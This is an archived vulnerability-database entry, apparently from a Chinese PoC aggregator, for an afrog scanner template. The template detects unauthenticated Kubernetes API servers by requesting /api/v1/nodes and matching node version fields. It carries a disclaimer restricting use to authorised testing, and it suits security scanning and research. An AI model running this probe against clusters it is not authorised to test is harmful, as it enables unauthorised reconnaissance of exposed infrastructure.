---
title: 'kubernetes-unauth: kubernetes Unauth'
cve: ''
severity: 高危
type: ''
vendor: ''
product: kubernetes
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/kubernetes-unauth.yaml
biupoc_url: https://poc.biu.life/ti/DuMQAACtY9GJyqG6kr2GCzj99GiDwRws923rfbmMp-RcPJtU1wl666KEdVgGNKsk_g
references:
- https://blog.carnal0wnage.com/2019/01/kubernetes-master-post.html
- https://carnal0wnage.attackresearch.com/2019/01/kubernetes-unauth-kublet-api-10250.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/cves/2019/CVE-2019-11248.yaml
- https://www.intigriti.com/researchers/blog/bug-bytes/bug-bytes-2
- https://medium.com/red-teaming-with-a-blue-team-mentality/low-hanging-fruit-often-abused-by-red-teams-b9a66026d89e
- https://www.aquasec.com/blog/kubernetes-exposed-exploiting-the-kubelet-api/
- https://securitylabs.datadoghq.com/cloud-security-atlas/vulnerabilities/unauthenticated-api-server/
---

# kubernetes-unauth: kubernetes Unauth

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DuMQAACtY9GJyqG6kr2GCzj99GiDwRws923rfbmMp-RcPJtU1wl666KEdVgGNKsk_g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：kubernetes
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

kubernetes Unauth

## PoC

```yaml
id: kubernetes-unauth

info:
  name: kubernetes Unauth
  author: mumu0215
  severity: high
  verified: false
  description: |-
    kubernetes Unauth
  tags: kubernetes,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /api/v1/nodes
    expression: 'response.status == 200 && response.content_type.contains("application/json") && response.body.bcontains(b"\"kubeletVersion\": \"v") && response.body.bcontains(b"\"containerRuntimeVersion\"")'
expression: r0()
```

独立文件：[`pocs/2025/2025_kubernetes-unauth-kubernetes-unauth.yaml`](../../pocs/2025/2025_kubernetes-unauth-kubernetes-unauth.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/kubernetes-unauth.yaml
- https://blog.carnal0wnage.com/2019/01/kubernetes-master-post.html
- https://carnal0wnage.attackresearch.com/2019/01/kubernetes-unauth-kublet-api-10250.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/cves/2019/CVE-2019-11248.yaml
- https://www.intigriti.com/researchers/blog/bug-bytes/bug-bytes-2
- https://medium.com/red-teaming-with-a-blue-team-mentality/low-hanging-fruit-often-abused-by-red-teams-b9a66026d89e
- https://www.aquasec.com/blog/kubernetes-exposed-exploiting-the-kubelet-api/
- https://securitylabs.datadoghq.com/cloud-security-atlas/vulnerabilities/unauthenticated-api-server/
